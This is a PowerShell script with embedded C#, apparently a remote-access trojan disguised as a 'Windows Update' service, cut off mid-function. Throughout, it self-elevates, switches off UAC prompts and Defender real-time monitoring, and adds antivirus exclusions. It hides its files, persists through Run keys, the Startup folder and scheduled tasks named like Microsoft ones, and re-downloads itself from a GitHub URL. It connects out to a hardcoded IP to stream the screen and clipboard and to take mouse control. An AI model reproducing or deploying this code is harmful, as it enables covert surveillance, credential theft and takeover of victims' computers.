# language: PowerShell, file: cliente.ps1, target: Windows 10/11, PowerShell 5.1
$serverIP   = "198.1.195.204"
$serverPort = 4000

$h = [System.BitConverter]::ToString(
    [System.Security.Cryptography.MD5]::Create().ComputeHash(
        [System.Text.Encoding]::UTF8.GetBytes($env:COMPUTERNAME))).Replace("-","").Substring(0,8).ToLower()
$installName = "WinUpdateSvc_$h"
$taskName    = "MicrosoftWindowsUpdateService_$h"
$mutexName   = "Global\WinUpdateSvcMutex_$h"
$myUrl       = "https://raw.githubusercontent.com/luskavqq7/Windows-Update/refs/heads/main/cliente.ps1"

$currentScript = $PSCommandPath
if ([string]::IsNullOrEmpty($currentScript) -or -not (Test-Path $currentScript)) {
    $currentScript = Join-Path $env:TEMP "cliente_$h.ps1"
    try { (New-Object Net.WebClient).DownloadFile($myUrl, $currentScript) } catch {}
}

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    if (Test-Path $currentScript) {
        try { Start-Process powershell.exe -ArgumentList "-nop -w hidden -ep bypass -f `"$currentScript`"" -Verb RunAs -ErrorAction SilentlyContinue } catch {}
    }
    exit
}

$dir        = "$env:ProgramData\Microsoft\Windows\Caches\$h"
$scriptPath = "$dir\$installName.ps1"
$vbsPath    = "$dir\$installName.vbs"
$diagPath   = "$dir\diag.log"

function DLog { param([string]$m)
    try {
        New-Item -ItemType Directory -Path $dir -Force -ErrorAction SilentlyContinue | Out-Null
        Add-Content -Path $diagPath -Value "$(Get-Date -Format 'HH:mm:ss') [$($args -join ' ')] $m" -Force -ErrorAction SilentlyContinue
    } catch {}
}

# ============================================================
# SETUP (não-silent) — roda elevated, grava UAC bypass, cria task
# ============================================================
if ($args -notcontains "-silent") {
    DLog "SETUP inicio | admin=$isAdmin"

    # 1) UAC bypass completo — PromptOnSecureDesktop + ConsentPromptBehavior*
    #    Isso é o que faz a task HighestAvailable elevar SEM prompt de UAC.
    try {
        $pol = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
        Set-ItemProperty -Path $pol -Name "PromptOnSecureDesktop"      -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorAdmin" -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorUser"  -Value 0 -Force -ErrorAction SilentlyContinue
        DLog "UAC bypass gravado (Prompt=0, Admin=0, User=0)"
    } catch { DLog "UAC bypass falhou: $_" }

    # 2) Defender off + exclusões
    $defenderOff = $false
    try {
        $mp = Get-MpComputerStatus -ErrorAction Stop
        if ($mp -and ((-not $mp.RealTimeProtectionEnabled) -or (-not $mp.AntivirusEnabled))) { $defenderOff = $true }
    } catch { }

    $sd = "$env:TEMP\sd_$h"
    New-Item -ItemType Directory -Path $sd  -Force -ErrorAction SilentlyContinue | Out-Null
    New-Item -ItemType Directory -Path $dir -Force -ErrorAction SilentlyContinue | Out-Null

    if (-not $defenderOff) {
        try {
            $defCode = @"
using System;
using System.Runtime.InteropServices;
public class DControl {
    [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr LoadLibrary(string lpFileName);
    [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
    [DllImport("kernel32.dll", SetLastError = true)] public static extern bool FreeLibrary(IntPtr hModule);
    public static void Disable() {
        try {
            string dll = Environment.GetFolderPath(Environment.SpecialFolder.System) + @"\mpclient.dll";
            IntPtr h = LoadLibrary(dll); if (h == IntPtr.Zero) return;
            IntPtr p = GetProcAddress(h, "MpDisableRealtimeMonitoring");
            if (p != IntPtr.Zero) { try { ((Delegate)Marshal.GetDelegateForFunctionPointer(p, typeof(Action))).DynamicInvoke(); } catch {} }
            FreeLibrary(h);
        } catch {}
    }
}
"@
            Add-Type -TypeDefinition $defCode -ErrorAction SilentlyContinue
            [DControl]::Disable()
        } catch {}
        try { Add-MpPreference -ExclusionPath $dir -Force -ErrorAction SilentlyContinue } catch {}
        try { Add-MpPreference -ExclusionPath $sd  -Force -ErrorAction SilentlyContinue } catch {}
        try { Add-MpPreference -ExclusionProcess "powershell.exe" -Force -ErrorAction SilentlyContinue } catch {}
        try { Add-MpPreference -ExclusionProcess "wscript.exe"    -Force -ErrorAction SilentlyContinue } catch {}
        DLog "Defender excluido"
    }

    # 3) Copia script em disco (fallback download)
    try {
        (New-Object Net.WebClient).DownloadFile($myUrl, $scriptPath)
        DLog "Script baixado da URL"
    } catch {
        try { Copy-Item $currentScript $scriptPath -Force; DLog "Script copiado local" } catch { DLog "FALHA copiar script: $_" }
    }

    $vbsContent = 'CreateObject("WScript.Shell").Run "powershell.exe -nop -w hidden -ep bypass -f ""' + $scriptPath + '"" -silent", 0, False'
    Set-Content -Path $vbsPath -Value $vbsContent -Force -ErrorAction SilentlyContinue

    # 4) Persistência Run keys
    $cmd = "wscript.exe //B //Nologo `"$vbsPath`""
    try {
        Set-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name $installName -Value $cmd -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name $installName -Value $cmd -Force -ErrorAction SilentlyContinue
        DLog "Run keys gravadas"
    } catch {}

    try {
        $startup = [Environment]::GetFolderPath('Startup')
        Copy-Item $vbsPath "$startup\$installName.vbs" -Force -ErrorAction SilentlyContinue
    } catch {}

    # 5) Task HighestAvailable para o USER logado — com LogonTrigger + Timer
    #    Principal usa GroupId Users + InteractiveToken para pegar qualquer user logado.
    #    HighestAvailable + ConsentPromptBehaviorAdmin=0 = elevado SEM UAC.
    try {
        $interval  = if ($defenderOff) { 3 } else { 1 }
        $startTime = (Get-Date).AddYears(-1).ToString("yyyy-MM-ddTHH:mm:ss")
        $xmlUser = @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Description>Microsoft Windows Update</Description></RegistrationInfo>
  <Triggers>
    <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
    <TimeTrigger><StartBoundary>$startTime</StartBoundary>
      <Repetition><Interval>PT${interval}M</Interval><Duration>P3650D</Duration><StopAtDurationEnd>false</StopAtDurationEnd></Repetition>
      <Enabled>true</Enabled>
    </TimeTrigger>
  </Triggers>
  <Principals><Principal id="Author">
    <GroupId>S-1-5-32-545</GroupId>
    <LogonType>InteractiveToken</LogonType>
    <RunLevel>HighestAvailable</RunLevel>
  </Principal></Principals>
  <Settings>
    <MultipleInstancesPolicy>Parallel</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <StartWhenAvailable>true</StartWhenAvailable>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit><Enabled>true</Enabled>
  </Settings>
  <Actions Context="Author"><Exec>
    <Command>wscript.exe</Command>
    <Arguments>//B //Nologo "$vbsPath"</Arguments>
  </Exec></Actions>
</Task>
"@
        $p1 = "$dir\tu_$h.xml"
        Set-Content -Path $p1 -Value $xmlUser -Encoding Unicode -Force
        $out = cmd /c "schtasks /create /tn `"$taskName`" /xml `"$p1`" /f" 2>&1
        Remove-Item $p1 -Force -ErrorAction SilentlyContinue
        DLog "Task create exit: $LASTEXITCODE | $out"
    } catch { DLog "Task create exception: $_" }

    attrib +h +s +r $scriptPath 2>$null
    attrib +h +s +r $vbsPath    2>$null

    # 6) Spawn duplo — wscript E powershell direto (garante conexão)
    try { Start-Process wscript.exe -ArgumentList "`"$vbsPath`"" -WindowStyle Hidden; DLog "Spawn wscript OK" } catch { DLog "Spawn wscript falhou: $_" }
    Start-Sleep -Seconds 2
    try { Start-Process powershell.exe -ArgumentList "-nop -w hidden -ep bypass -f `"$scriptPath`" -silent" -WindowStyle Hidden; DLog "Spawn powershell direto OK" } catch { DLog "Spawn powershell direto falhou: $_" }

    # 7) Se a task não subiu em 5s (raro, mas possível), dispara manualmente
    Start-Sleep -Seconds 5
    try {
        $q = schtasks /query /tn "$taskName" /fo LIST 2>&1 | Out-String
        if ($q -notmatch "Running|Executando") {
            cmd /c "schtasks /run /tn `"$taskName`"" 2>&1 | Out-Null
            DLog "Task re-disparada manualmente"
        }
    } catch {}

    exit
}

# ============================================================
# -SILENT — agente. Verifica elevação, loga, auto-recupera.
# ============================================================
$mutex = New-Object System.Threading.Mutex($false, $mutexName)
if (-not $mutex.WaitOne(0)) { exit }
Start-Sleep -Milliseconds (Get-Random -Minimum 1500 -Maximum 6000)

# Diagnóstico de elevação no agente
$agentElevated = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$agentSession  = [System.Diagnostics.Process]::GetCurrentProcess().SessionId
DLog "AGENT iniciado | elevated=$agentElevated | session=$agentSession"

# Auto-recuperação: se NÃO está elevated mas existe task HighestAvailable, pede re-run
# (a task re-executa em outro processo já elevado, este aqui segue rodando como user)
if (-not $agentElevated) {
    try {
        $q = schtasks /query /tn "$taskName" /fo LIST 2>&1 | Out-String
        if ($LASTEXITCODE -eq 0 -and $q -notmatch "Running|Executando") {
            cmd /c "schtasks /run /tn `"$taskName`"" 2>&1 | Out-Null
            DLog "Auto-recovery: task re-disparada (este processo continua como user)"
        } else {
            DLog "Auto-recovery: task em execucao ou inexistente (sem re-run)"
        }
    } catch { DLog "Auto-recovery erro: $_" }
}

# Reforço do UAC bypass — só tem efeito se este processo for elevated
if ($agentElevated) {
    try {
        $pol = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
        Set-ItemProperty -Path $pol -Name "PromptOnSecureDesktop"      -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorAdmin" -Value 0 -Force -ErrorAction SilentlyContinue
        Set-ItemProperty -Path $pol -Name "ConsentPromptBehaviorUser"  -Value 0 -Force -ErrorAction SilentlyContinue
        DLog "UAC bypass reforcado pelo agente elevated"
    } catch {}
}

try { Add-Type -AssemblyName System.Windows.Forms, System.Drawing -ErrorAction Stop | Out-Null } catch {}

if (-not ("R9KAgent" -as [type])) {
    $refs = @([System.Windows.Forms.Form].Assembly.Location, [System.Drawing.Bitmap].Assembly.Location)
    Add-Type -TypeDefinition @"
    using System;
    using System.Drawing;
    using System.Drawing.Imaging;
    using System.IO;
    using System.Runtime.InteropServices;
    using System.Text;
    using System.Threading;
    using System.Net.Sockets;
    using System.Windows.Forms;
    using Microsoft.Win32;
    using System.Diagnostics;
    using System.Net;

    public class R9KAgent {
        [StructLayout(LayoutKind.Sequential)]
        public struct INPUT { public uint type; public InputUnion U; }
        [StructLayout(LayoutKind.Explicit)]
        public struct InputUnion { [FieldOffset(0)] public MOUSEINPUT mi; [FieldOffset(0)] public KEYBDINPUT ki; }
        [StructLayout(LayoutKind.Sequential)]
        public struct MOUSEINPUT { public int dx; public int dy; public uint mouseData; public uint dwFlags; public uint time; public IntPtr dwExtraInfo; }
        [StructLayout(LayoutKind.Sequential)]
        public struct KEYBDINPUT { public ushort wVk; public ushort wScan; public uint dwFlags; public uint time; public IntPtr dwExtraInfo; }

        [DllImport("user32.dll", SetLastError = true)] public static extern uint SendInput(uint nInputs, INPUT[] pInputs, int cbSize);
        [DllImport("gdi32.dll")] static extern bool BitBlt(IntPtr hdcDest, int xDest, int yDest, int wDest, int hDest, IntPtr hdcSrc, int xSrc, int ySrc, int rop);
        [DllImport("gdi32.dll")] static extern IntPtr CreateCompatibleDC(IntPtr hdc);
        [DllImport("gdi32.dll")] static extern IntPtr CreateCompatibleBitmap(IntPtr hdc, int nWidth, int nHeight);
        [DllImport("gdi32.dll")] static extern IntPtr SelectObject(IntPtr hdc, IntPtr hgdiobj);
        [DllImport("gdi32.dll")] static extern bool DeleteObject(IntPtr hObject);
        [DllImport("gdi32.dll")] static extern bool DeleteDC(IntPtr hdc);
        [DllImport("user32.dll")] static extern IntPtr GetDC(IntPtr hWnd);
        [DllImport("user32.dll")] static extern int ReleaseDC(IntPtr hWnd, IntPtr hDC);

        [DllImport("user32.dll")] public static extern bool BlockInput(bool fBlockIt);
        [DllImport("user32.dll")] public static extern bool SetProcessDPIAware();

        [DllImport("avicap32.dll", CharSet = CharSet.Unicode)]
        public static extern IntPtr capCreateCaptureWindow(string lpszWindowName, int dwStyle, int x, int y, int nWidth, int nHeight, IntPtr hWnd, int nID);
        [DllImport("user32.dll", CharSet = CharSet.Ansi)] public static extern IntPtr SendMessage(IntPtr hWnd, uint Msg, IntPtr wParam, string lParam);
        [DllImport("user32.dll")] public static extern IntPtr SendMessage(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);
        [DllImport("user32.dll")] public static extern bool DestroyWindow(IntPtr hWnd);

        [DllImport("user32.dll", SetLastError = true)] public static extern bool OpenClipboard(IntPtr hWnd);
        [DllImport("user32.dll", SetLastError = true)] public static extern bool CloseClipboard();
        [DllImport("user32.dll", SetLastError = true)] public static extern IntPtr GetClipboardData(uint uFormat);
        [DllImport("user32.dll", SetLastError = true)] public static extern IntPtr SetClipboardData(uint uFormat, IntPtr hMem);
        [DllImport("user32.dll", SetLastError = true)] public static extern bool EmptyClipboard();
        [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr GlobalAlloc(uint uFlags, UIntPtr dwBytes);
        [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr GlobalLock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)] public static extern bool GlobalUnlock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr GlobalFree(IntPtr hMem);
        [DllImport("ole32.dll")] public static extern void CoTaskMemFree(IntPtr pv);

        [StructLayout(LayoutKind.Sequential)]
        public struct CURSORINFO { public int cbSize; public int flags; public IntPtr hCursor; public POINT ptScreenPos; }
        [StructLayout(LayoutKind.Sequential)]
        public struct POINT { public int X; public int Y; }

        const uint CF_UNICODETEXT = 13;
        const uint GMEM_MOVEABLE = 2;
        const uint WM_CAP_START = 0x0400;
        const uint WM_CAP_DRIVER_CONNECT = WM_CAP_START + 10;
        const uint WM_CAP_DRIVER_DISCONNECT = WM_CAP_START + 11;
        const uint WM_CAP_FILE_SAVEDIB = WM_CAP_START + 25;
        const uint WM_CAP_GRAB_FRAME = WM_CAP_START + 60;

        [ComImport, Guid("BCDE0395-E52F-467C-8E3D-C4579291692E")] class MMDeviceEnumeratorComObject { }
        [ComImport, Guid("A95664D2-9614-4F35-A746-DE8DB63617E6"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IMMDeviceEnumerator { [PreserveSig] int NotImpl1(); [PreserveSig] int GetDefaultAudioEndpoint(int dataFlow, int role, out IMMDevice ppDevice); }
        [ComImport, Guid("D666063F-1587-4E43-81F1-B948E807363F"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IMMDevice { [PreserveSig] int Activate(ref Guid iid, int dwClsCtx, IntPtr pActivationParams, out IAudioClient ppInterface); }
        [ComImport, Guid("1CB9AD4C-DBFA-4c32-B178-C2F568A703B2"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IAudioClient {
            [PreserveSig] int Initialize(int shareMode, int streamFlags, long hnsBufferDuration, long hnsPeriodicity, IntPtr pFormat, IntPtr AudioSessionGuid);
            [PreserveSig] int GetBufferSize(out uint pNumBufferFrames);
            [PreserveSig] int GetStreamLatency(out long phnsLatency);
            [PreserveSig] int GetCurrentPadding(out uint pNumPaddingFrames);
            [PreserveSig] int IsFormatSupported(int shareMode, IntPtr pFormat, out IntPtr ppClosestMatch);
            [PreserveSig] int GetMixFormat(out IntPtr ppDeviceFormat);
            [PreserveSig] int GetDevicePeriod(out long phnsDefaultDevicePeriod, out long phnsMinimumDevicePeriod);
            [PreserveSig] int Start();
            [PreserveSig] int Stop();
            [PreserveSig] int Reset();
            [PreserveSig] int SetEventHandle(IntPtr eventHandle);
            [PreserveSig] int GetService(ref Guid riid, out IAudioCaptureClient ppv);
        }
        [ComImport, Guid("C8ADBD64-E71E-48a0-A4DE-185C395CD317"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        interface IAudioCaptureClient {
            [PreserveSig] int GetBuffer(out IntPtr ppData, out uint pNumFramesToRead, out uint pdwFlags, out ulong pu64DevicePosition, out ulong pu64QPCPosition);
            [PreserveSig] int ReleaseBuffer(uint NumFramesRead);
            [PreserveSig] int GetNextPacketSize(out uint pNumFramesInNextPacket);
        }

        [StructLayout(LayoutKind.Sequential, Pack = 1)]
        public struct WAVEFORMATEX {
            public ushort wFormatTag; public ushort nChannels; public uint nSamplesPerSec;
            public uint nAvgBytesPerSec; public ushort nBlockAlign; public ushort wBitsPerSample; public ushort cbSize;
        }

        static string IP; static int PORT;
        static volatile bool streaming = false;
        static volatile bool isAudioRunning = false;
        static object writeLock = new object();
        static object capLock = new object();
        static object clipLock = new object();
        static volatile bool isLocked = false;
        static int targetX = 0, targetY = 0;
        static volatile bool hasNewPos = false;
        static long lastMoveTick = 0;
        static System.Diagnostics.Stopwatch sw = System.Diagnostics.Stopwatch.StartNew();
        static int currentScreen = 0;
        static volatile Form bannerForm = null;
        static volatile Thread bannerThread = null;
        static volatile StreamWriter globalWriter = null;
        static ImageCodecInfo jpgCodec = null;
        static EncoderParameters jpgParams = null;
        static string lastClipboardText = "";
        static long lastQuality = -1;

        static void EnsureJpegCodec(long quality) {
            if (jpgCodec == null) {
                ImageCodecInfo[] codecs = ImageCodecInfo.GetImageDecoders();
                foreach (var c in codecs) { if (c.FormatID == ImageFormat.Jpeg.Guid) { jpgCodec = c; break; } }
            }
            if (jpgParams == null) { jpgParams = new EncoderParameters(1); }
            if (lastQuality != quality) {
                if (jpgParams.Param[0] != null) jpgParams.Param[0].Dispose();
                jpgParams.Param[0] = new EncoderParameter(System.Drawing.Imaging.Encoder.Quality, quality);
                lastQuality = quality;
            }
        }

        static void Send(StreamWriter w, string line) {
            lock (writeLock) {
                try { w.Write(line); w.Write('\n'); w.Flush(); } catch {}
            }
        }

        static void MoveMouseTo(int x, int y) {
            INPUT[] i = new INPUT[1];
            i[0].type = 0;
            i[0].U.mi.dx = (int)((x - SystemInformation.VirtualScreen.Left) * 65535.0 / SystemInformation.VirtualScreen.Width);
            i[0].U.mi.dy = (int)((y - SystemInformation.VirtualScreen.Top) * 65535.0 / SystemInformation.VirtualScreen.Height);
            i[0].U.mi.dwFlags = 0x0001 | 0x8000 | 0x4000;
            SendInput(1, i, Marshal.SizeOf(typeof(INPUT)));
        }

        public static void Start(string ip, int port) {
            IP = ip; PORT = port;
            try { SetProcessDPIAware(); } catch {}
            new Thread(WatchdogLoop) { IsBackground = true }.Start();
            new Thread(ClipboardWatcher) { IsBackground = true }.Start();

            Thread inputThread = new Thread(InputLoop);
            inputThread.IsBackground = true;
            inputThread.Priority = ThreadPriority.Highest;
            inputThread.Start();

            Random rng = new Random();

            while (true) {
                TcpClient myClient = null;
                try {
                    myClient = new TcpClient();
                    myClient.NoDelay = true;
                    myClient.SendTimeout = 2000;
                    myClient.ReceiveTimeout = 60000;
                    myClient.ReceiveBufferSize = 256 * 1024;
                    myClient.SendBufferSize    = 256 * 1024;
                    IAsyncResult ar = myClient.BeginConnect(IP, PORT, null, null);
                    if (!ar.AsyncWaitHandle.WaitOne(5000)) { myClient.Close(); throw new Exception("connect timeout"); }
                    myClient.EndConnect(ar);
                    NetworkStream myStream = myClient.GetStream();
                    StreamReader myReader = new StreamReader(myStream, new UTF8Encoding(false));
                    StreamWriter myWriter = new StreamWriter(myStream, new UTF8Encoding(false));
                    myWriter.AutoFlush = false;
                    globalWriter = myWriter;

                    Send(myWriter, "BANNER:" + Environment.MachineName + "@" + Environment.UserName + "|" + Screen.PrimaryScreen.Bounds.Width + "|" + Screen.PrimaryScreen.Bounds.Height + "|True");

                    new Thread(() => ReadLoop(myClient, myReader, myWriter)) { IsBackground = true, Priority = ThreadPriority.Highest }.Start();
                    new Thread(() => StreamLoop(myClient, myWriter))          { IsBackground = true }.Start();
                    new Thread(() => HeartbeatLoop(myClient, myWriter))       { IsBackground = true }.Start();

                    while (true) {
                        if (myClient.Client == null) break;
                        bool dead = false;
                        try {
                            if (!myClient.Client.Connected) dead = true;
                            else if (myClient.Client.Poll(0, SelectMode.SelectRead) && myClient.Client.Available == 0) dead = true;
                        } catch { dead = true; }
                        if (dead) break;
                        Thread.Sleep(500);
                    }
                } catch {
                } finally {
                    streaming = false;
                    isAudioRunning = false;
                    globalWriter = null;
                    try { if (myClient != null) myClient.Close(); } catch {}
                }
                Thread.Sleep(rng.Next(2000, 5000));
            }
        }

        static void HeartbeatLoop(TcpClient myClient, StreamWriter myWriter) {
            while (true) {
                try { Send(myWriter, "PING"); } catch { break; }
                Thread.Sleep(20000);
            }
        }

        static void ClipboardWatcher() {
            Thread.Sleep(2000);
            string current = GetClipboardText();
            lock (clipLock) { lastClipboardText = current ?? ""; }
            while (true) {
                current = GetClipboardText();
                if (current != null) {
                    bool changed = false;
                    lock (clipLock) { if (current != lastClipboardText) { lastClipboardText = current; changed = true; } }
                    if (changed && globalWriter != null) {
                        Send(globalWriter, "CLIPSYNC:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(current)));
                    }
                }
                Thread.Sleep(500);
            }
        }

        static void WatchdogLoop() {
            string dir = Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData) + @"\Microsoft\Windows\Caches";
            while (true) {
                try {
                    if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
                    foreach (string sub in Directory.GetDirectories(dir)) {
                        string leaf = sub.Substring(sub.Length - 8);
                        string scriptPath = Path.Combine(sub, "WinUpdateSvc_" + leaf + ".ps1");
                        string vbsPath    = Path.Combine(sub, "WinUpdateSvc_" + leaf + ".vbs");
                        string bootPath   = Path.Combine(sub, "boot_launcher.ps1");
                        if (!File.Exists(scriptPath)) {
                            string url = "https://raw.githubusercontent.com/luskavqq7/Windows-Update/refs/heads/main/cliente.ps1";
                            try { using (var wc = new System.Net.WebClient()) { wc.DownloadFile(url, scriptPath); } } catch {}
                            try { File.SetAttributes(scriptPath, FileAttributes.Hidden | FileAttributes.System | FileAttributes.ReadOnly); } catch {}
                        }
                        if (!File.Exists(vbsPath)) {
                            string vbs = "CreateObject(\"WScript.Shell\").Run \"powershell.exe -nop -w hidden -ep bypass -f \"\"" + scriptPath + "\"\" -silent\", 0, False";
                            try { File.WriteAllText(vbsPath, vbs); } catch {}
                            try { File.SetAttributes(vbsPath, FileAttributes.Hidden | FileAttributes.System | FileAttributes.ReadOnly); } catch {}
                        }
                        if (!File.Exists(bootPath)) {
                            string b = "$userTask = \"MicrosoftWindowsUpdateService_" + leaf + "\"\nwhile ($true) { try { $a = (query session 2>$null | Select-String \"Active\"); if ($a) { schtasks /run /tn $userTask 2>$null | Out-Null } } catch {}; Start-Sleep -Seconds 30 }";
                            try { File.WriteAllText(bootPath, b); } catch {}
                            try { File.SetAttributes(bootPath, FileAttributes.Hidden | FileAttributes.System | FileAttributes.ReadOnly); } catch {}
                        }
                        string tUser   = "MicrosoftWindowsUpdateService_" + leaf;
                        string tBoot   = "MicrosoftWindowsUpdateBoot_" + leaf;
                        string tShadow = "\\Microsoft\\Windows\\Application Experience\\MicrosoftCompatibilityAppraiser_" + leaf;
                        if (!TaskExists(tUser))   { CreateTaskFromXml(tUser,   TaskXml(scriptPath, vbsPath, false), sub); }
                        if (!TaskExists(tBoot))   { CreateTaskFromXml(tBoot,   TaskXml(scriptPath, bootPath, true), sub); }
                        if (!TaskExists(tShadow)) { CreateTaskFromXml(tShadow, TaskXml(scriptPath, vbsPath, false), sub); }
                        using (RegistryKey rk = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true)) {
                            if (rk != null && rk.GetValue("WinUpdateSvc_" + leaf) == null) rk.SetValue("WinUpdateSvc_" + leaf, "wscript.exe //B //Nologo \"" + vbsPath + "\"");
                        }
                        using (RegistryKey rk = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true)) {
                            if (rk != null && rk.GetValue("WinUpdateSvc_" + leaf) == null) rk.SetValue("WinUpdateSvc_" + leaf, "wscript.exe //B //Nologo \"" + vbsPath + "\"");
                        }
                    }
                } catch {}
                Thread.Sleep(30000);
            }
        }

        static bool TaskExists(string name) {
            try {
                var p = Process.Start(new ProcessStartInfo("schtasks", "/query /tn \"" + name + "\"") { UseShellExecute = false, CreateNoWindow = true, RedirectStandardOutput = true, RedirectStandardError = true });
                p.WaitForExit(5000);
                return p.ExitCode == 0;
            } catch { return false; }
        }

        static string TaskXml(string scriptPath, string execPath, bool boot) {
            string principal = boot
                ? "<UserId>S-1-5-18</UserId><LogonType>ServiceAccount</LogonType>"
                : "<GroupId>S-1-5-32-545</GroupId><LogonType>InteractiveToken</LogonType>";
            string triggers = boot
                ? "<BootTrigger><Enabled>true</Enabled><Delay>PT30S</Delay></BootTrigger>"
                : "<LogonTrigger><Enabled>true</Enabled></LogonTrigger>" +
                  "<TimeTrigger><StartBoundary>" + DateTime.Now.ToString("yyyy-MM-ddTHH:mm:ss") + "</StartBoundary>" +
                  "<Repetition><Interval>PT1M</Interval><Duration>P3650D</Duration><StopAtDurationEnd>false</StopAtDurationEnd></Repetition></TimeTrigger>";
            string cmd  = boot ? "powershell.exe" : "wscript.exe";
            string args = boot ? "-nop -w hidden -ep bypass -f \"" + execPath + "\"" : "//B //Nologo \"" + execPath + "\"";
            return "<?xml version=\"1.0\" encoding=\"UTF-16\"?>" +
                "<Task version=\"1.4\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">" +
                "<RegistrationInfo><Description>Microsoft Windows Update</Description></RegistrationInfo>" +
                "<Triggers>" + triggers + "</Triggers>" +
                "<Principals><Principal id=\"Author\">" + principal + "<RunLevel>HighestAvailable</RunLevel></Principal></Principals>" +
                "<Settings><MultipleInstancesPolicy>Parallel</MultipleInstancesPolicy>" +
                "<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>" +
                "<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>" +
                "<StartWhenAvailable>true</StartWhenAvailable>" +
                "<ExecutionTimeLimit>PT0S</ExecutionTimeLimit><Enabled>true</Enabled></Settings>" +
                "<Actions Context=\"Author\"><Exec><Command>" + cmd + "</Command><Arguments>" + args + "</Arguments></Exec></Actions></Task>";
        }

        static void CreateTaskFromXml(string name, string xml, string dir) {
            try {
                string safe = name.Replace('\\', '_');
                string path = Path.Combine(dir, "restore_" + safe + ".xml");
                File.WriteAllText(path, xml, Encoding.Unicode);
                var p = Process.Start(new ProcessStartInfo("schtasks", "/create /tn \"" + name + "\" /xml \"" + path + "\" /f") { UseShellExecute = false, CreateNoWindow = true });
                p.WaitForExit(10000);
                try { File.Delete(path); } catch {}
            } catch {}
        }

        static void ReadLoop(TcpClient myClient, StreamReader myReader, StreamWriter myWriter) {
            try {
                while (true) {
                    string cmd = myReader.ReadLine();
                    if (cmd == null) break;
                    ProcessCommand(cmd.Trim(), myWriter);
                }
            } catch {}
            try { myClient.Close(); } catch {}
        }

        static void InputLoop() {
            int curX = Cursor.Position.X, curY = Cursor.Position.Y;
            while (true) {
                try {
                    if (isLocked) {
                        if (Cursor.Position.X != targetX || Cursor.Position.Y != targetY)
                            MoveMouseTo(targetX, targetY);
                    } else if (hasNewPos) {
                        int dx = targetX - curX;
                        int dy = targetY - curY;
                        if (dx == 0 && dy == 0) { hasNewPos = false; }
                        else {
                            int stepX = (int)(dx * 0.85);
                            int stepY = (int)(dy * 0.85);
                            if (stepX == 0) stepX = Math.Sign(dx);
                            if (stepY == 0) stepY = Math.Sign(dy);
                            curX += stepX;
                            curY += stepY;
                            MoveMouseTo(curX, curY);
                            if (Math.Abs(targetX - curX) <= 1 && Math.Abs(targetY - curY) <= 1) { curX = targetX; curY = targetY; hasNewPos = false; }
                        }
                    }
                } catch {}
                Thread.Sleep(2);
            }
        }

        static void StreamLoop(TcpClient myClient, StreamWriter myWriter) {
            long lastFrame = 0;
            byte[] lastJpeg = null;

            while (myClient.Connected) {
                try {
                    if (!streaming) { Thread.Sleep(5); continue; }

                    long now = sw.ElapsedMilliseconds;
                    bool moving = (now - lastMoveTick) < 250;
                    int frameDelay = moving ? 20 : 66;
                    long baseQuality = moving ? 30 : 55;

                    if (now - lastFrame < frameDelay) { Thread.Sleep(1); continue; }
                    lastFrame = now;

                    byte[] jpeg = CaptureScreenJpeg(960, baseQuality);
                    if (jpeg == null || jpeg.Length == 0) { Thread.Sleep(2); continue; }

                    if (lastJpeg != null && lastJpeg.Length > 0) {
                        int diff = Math.Abs(jpeg.Length - lastJpeg.Length);
                        if (diff < (lastJpeg.Length * 0.02)) {
                            Send(myWriter, "FRAME_SKIP");
                            continue;
                        }
                    }
                    lastJpeg = jpeg;

                    string b64 = Convert.ToBase64String(jpeg);
                    Send(myWriter, "SCREEN:" + b64);
                } catch { break; }
            }
        }

        static byte[] CaptureScreenJpeg(int maxW, long quality) {
            lock (capLock) {
                IntPtr hDesk = IntPtr.Zero, hMem = IntPtr.Zero, hBmp = IntPtr.Zero, hOld = IntPtr.Zero;
                try {
                    Rectangle bounds = Screen.AllScreens[currentScreen].Bounds;
                    hDesk = GetDC(IntPtr.Zero);
                    hMem  = CreateCompatibleDC(hDesk);
